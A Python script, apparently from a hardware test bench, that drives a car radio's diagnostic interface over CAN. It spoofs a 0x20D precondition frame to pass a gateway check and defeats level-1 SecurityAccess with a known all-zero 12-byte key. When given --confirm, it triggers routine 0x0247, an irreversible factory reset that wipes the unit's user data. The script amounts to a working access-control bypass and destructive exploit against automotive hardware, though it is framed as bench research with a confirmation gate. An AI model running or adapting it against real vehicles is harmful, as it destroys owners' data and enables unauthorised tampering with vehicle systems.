#!/usr/bin/env python3
"""Attempt RID 0x0247 (vehicle-settings restore + wipeUserData / factory reset) over direct
CAN-UDS on can0 -- a ONE-OFF bench experiment, not a daemon-gated pibench op.

Evidence (zero-guessing -- every byte below traces to a cited doc, none invented here):
  research/mdi2-bench-sessions/MDI2_RAW_UDS_BYPASS_GUIDE.md, "Direct CAN prerequisite resolved,
  2026-11-17" and "Direct CAN bench retest, 2026-11-17": the RH850 VIP gate at RAM FEBD3725
  requires CAN 0x20D byte4 (zero-based) bits 5-7 == 2 before it forwards RID 0247 through
  4E2FC; sequence is extended session (10 03) -> level-1 SecurityAccess (27 01 / 27 02 +
  DEGENERATE_KEY, a 12-byte zero key -- the same bench-confirmed degenerate key RID 0249 uses)
  -> RoutineControl start (31 01 02 47) -> positive response 71 01 02 47 (via an intermediate
  7F 31 78 responsePending). Historical result (2026-11-07, via MDI2/T1, DIFFERENT prerequisite
  -- BCM F085 Service Mode, not 0x20D): same UDS tail, owner-confirmed factory reset.

  On THIS pibench's own pinned harness profile (/var/lib/pibench/harness-profile.json), the
  native 0x20D frame is `af176db58210` (DLC 6) -- byte4 = 0x82, matching the doc's "82->42"
  exactly (same captured profile). MODIFIED_20D holds byte4 = (0x82 & 0x1F) | (2 << 5) = 0x42,
  all other bytes preserved, per the doc's own transform.

THIS IS IRREVERSIBLE: a successful 31 01 02 47 wipes all AAOS user data/settings on the radio
currently energized. Requires --confirm. Does nothing destructive without it (session + seed +
key alone are non-destructive; only the RoutineControl start is).

Architecture (reused, not re-derived): the same scaffolding as calibration_write_can0.py --
full captured-profile replay with native 0x20D excluded (can0_radio.transmit), a precondition-
injector thread holding MODIFIED_20D at ~100 ms (NO 0x284 override -- not documented as needed
for this routine, unlike the calibration-write precondition), and Can0CalDiagnostics.uds() --
imported unchanged -- for every UDS step (it already has the multi-frame ISO-TP + 7F..78
responsePending handling a 31-byte SecurityAccess seed needs; nothing here reimplements that).

Run under the pibench-core lease exactly like calibration_write_can0.py (--no-lock,
PIBENCH_CORE_OWNS_CAN=1), e.g.:
  token=$(ctl can.lease.acquire holder=factory-reset-0247 | jq -r .token)
  python3 factory_reset_can0.py --no-lock --iface can0 --confirm --json-out /tmp/r.json
  ctl can.lease.release token=$token
"""
from __future__ import annotations

import argparse
import contextlib
import json
import socket
import struct
import sys
import threading
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from calibration_write_can5 import DEGENERATE_KEY  # noqa: E402
from calibration_write_can0 import (  # noqa: E402  (reuse, not redefine)
    Can0CalDiagnostics,
    CAN_FRAME,
    _ready_events,
)
import can0_radio  # noqa: E402
import radio_on  # noqa: E402
from bench_can_validation import load_bench, verified_profile  # noqa: E402
from boot_radio_elk import validate_keepalive  # noqa: E402

NATIVE_20D = 0x20D
NATIVE_20D_DATA = bytes.fromhex("af176db58210")          # pinned harness profile, this bench
MODIFIED_20D_DATA = bytes.fromhex("af176db54210")        # byte4: 0x82 -> 0x42 (bits 5-7 = 2)
RID_0247 = bytes.fromhex("31010247")
DEFAULT_PROFILE = Path("/var/lib/pibench/harness-profile.json")
INJECT_PERIOD_S = 0.1
SETTLE_S = 1.0
UDS_TIMEOUT_S = 8.0


def build_filtered_profile(bench, profile_path):
    """Exactly calibration_write_can0.build_filtered_profile's technique: validate the pinned
    on-disk profile first, then drop the native 0x20D frame (the injector supplies it)."""
    profile = verified_profile(bench, profile_path)
    validate_keepalive(profile)
    kept = [(f, o) for f, o in zip(profile.frames, profile.offsets) if f.can_id != NATIVE_20D]
    filtered = bench.Profile(tuple(f for f, _ in kept), tuple(o for _, o in kept),
                             profile.period, profile.cycles)
    print(f"replay profile: {len(filtered.frames)} frames "
          f"(excluded native 0x20D; injector supplies the modified byte4 version)", flush=True)
    return filtered


def run(args) -> dict:
    bench = load_bench(args.tools)
    filtered = build_filtered_profile(bench, args.profile)

    totals = radio_on.Totals()
    replay_stop = radio_on.Stop()
    replay_error: dict = {}
    replay_ready = threading.Event()
    inject_stop = threading.Event()
    steps: list[dict] = []
    result: dict = {"ok": False, "steps": steps, "error": "no result"}

    def replay_worker(sock):
        try:
            events = radio_on.scheduled_events("full", filtered, None, None)
            can0_radio.transmit(sock, _ready_events(events, totals, replay_ready),
                                replay_stop, totals)
        except BaseException as error:  # noqa: BLE001 -- surfaced to the main thread
            replay_error["error"] = error
            replay_ready.set()

    lock_cm = (contextlib.nullcontext() if args.no_lock
               else can0_radio.schedule_lock(args.lock, "factory-reset-can0"))
    inject_sock = None
    transport = None
    with lock_cm:
        if not args.virtual:
            can0_radio.check_interface(args.iface)
        with can0_radio.drained_adapter(args.iface, totals, enabled=not args.no_drain and not args.virtual):
            replay_sock = can0_radio.open_can(args.iface)
            replay_thread = threading.Thread(target=replay_worker, args=(replay_sock,),
                                             name="can0-replay", daemon=True)
            replay_thread.start()
            try:
                # NOTE: scheduled_events("full", ...) with on_startup_done=None blocks the
                # replay_ready signal on nothing but admission -- mirrors calibration_write_can0.
                if not replay_ready.wait(30):
                    raise TimeoutError("no admitted full-profile replay within 30 s")
                if "error" in replay_error:
                    raise replay_error["error"]
                print(f"replay admitted (confirmed={totals.admitted}); bus is live", flush=True)

                inject_sock = socket.socket(socket.PF_CAN, socket.SOCK_RAW, socket.CAN_RAW)
                inject_sock.bind((args.iface,))

                def injector():
                    while not inject_stop.is_set():
                        try:
                            inject_sock.send(CAN_FRAME.pack(
                                NATIVE_20D, len(MODIFIED_20D_DATA),
                                MODIFIED_20D_DATA.ljust(8, b"\0")))
                        except OSError as error:
                            print(f"precondition injector send failed: {error}", flush=True)
                        time.sleep(INJECT_PERIOD_S)

                inject_thread = threading.Thread(target=injector, name="precondition-20d",
                                                 daemon=True)
                inject_thread.start()
                print(f"holding modified 0x20D ({MODIFIED_20D_DATA.hex()}, byte4 bits5-7=2) "
                      f"for {SETTLE_S}s before the UDS sequence", flush=True)
                time.sleep(SETTLE_S)

                transport = Can0CalDiagnostics(args.iface, timeout=UDS_TIMEOUT_S)

                def step(name, payload):
                    try:
                        resp = transport.uds(payload)
                        ok = True
                        err = None
                    except (RuntimeError, TimeoutError) as e:
                        resp = None
                        ok = False
                        err = str(e)
                    rec = {"step": name, "request": payload.hex().upper(),
                           "response": resp.hex().upper() if resp else None,
                           "ok": ok, "error": err}
                    steps.append(rec)
                    print(f"{name}: {'OK ' + rec['response'] if ok else 'FAILED ' + str(err)}",
                          flush=True)
                    return resp, ok

                _, ok1 = step("10 03 (extended session)", bytes.fromhex("1003"))
                if not ok1:
                    result = {"ok": False, "steps": steps,
                              "error": "extended session refused; nothing further sent"}
                    return result
                seed, ok2 = step("27 01 (SecurityAccess seed, level 1)", bytes.fromhex("2701"))
                if not ok2:
                    result = {"ok": False, "steps": steps,
                              "error": "SecurityAccess seed request refused"}
                    return result
                _, ok3 = step("27 02 (key = DEGENERATE_KEY, 12 zero bytes)",
                             bytes.fromhex("2702") + DEGENERATE_KEY)
                if not ok3:
                    result = {"ok": False, "steps": steps,
                              "error": "SecurityAccess key rejected"}
                    return result
                if not args.confirm:
                    result = {"ok": False, "steps": steps,
                              "error": "--confirm not given; session+security opened but "
                                       "31 01 02 47 (the destructive step) was NOT sent",
                              "dry_run": True}
                    return result
                resp4, ok4 = step("31 01 02 47 (RoutineControl start RID 0247)", RID_0247)
                result = {"ok": ok4, "steps": steps,
                          "note": "owner must visually confirm the wipe on the radio screen; "
                                  "this script only reports the UDS exchange outcome",
                          "error": None if ok4 else f"RID 0247 start rejected: {resp4}"}
                return result
            finally:
                inject_stop.set()
                # Best-effort: restore the native (unmodified) 0x20D once before handing the
                # bus back, mirroring the documented "original 20D payload was restored".
                if inject_sock is not None:
                    with contextlib.suppress(OSError):
                        inject_sock.send(CAN_FRAME.pack(NATIVE_20D, len(NATIVE_20D_DATA),
                                                        NATIVE_20D_DATA.ljust(8, b"\0")))
                    with contextlib.suppress(OSError):
                        inject_sock.close()
                replay_stop.signum = 1   # radio_on.Stop: transmit() checks `stop.signum`, no .set()
                replay_thread.join(timeout=5)
                with contextlib.suppress(OSError):
                    replay_sock.close()
                if transport is not None:
                    with contextlib.suppress(Exception):
                        transport._stop.set()


def main(argv=None) -> int:
    p = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    p.add_argument("--iface", default="can0")
    p.add_argument("--tools", type=Path, default=can0_radio.default_tools())
    p.add_argument("--profile", type=Path, default=DEFAULT_PROFILE)
    p.add_argument("--lock", default="/run/pibench/can0-schedule.lock")
    p.add_argument("--no-lock", action="store_true",
                   help="skip the schedule lock (pibench-core already owns can0 exclusively "
                        "under its lease)")
    p.add_argument("--no-drain", action="store_true")
    p.add_argument("--virtual", action="store_true")
    p.add_argument("--confirm", action="store_true",
                   help="actually send 31 01 02 47 (irreversible). Without it, this stops "
                        "after a successful SecurityAccess and reports a dry run.")
    p.add_argument("--json-out", type=Path, default=None)
    args = p.parse_args(argv)

    result = run(args)
    print(json.dumps(result, indent=2))
    if args.json_out:
        args.json_out.write_text(json.dumps(result, indent=2))
    return 0 if result.get("ok") else 1


if __name__ == "__main__":
    sys.exit(main())
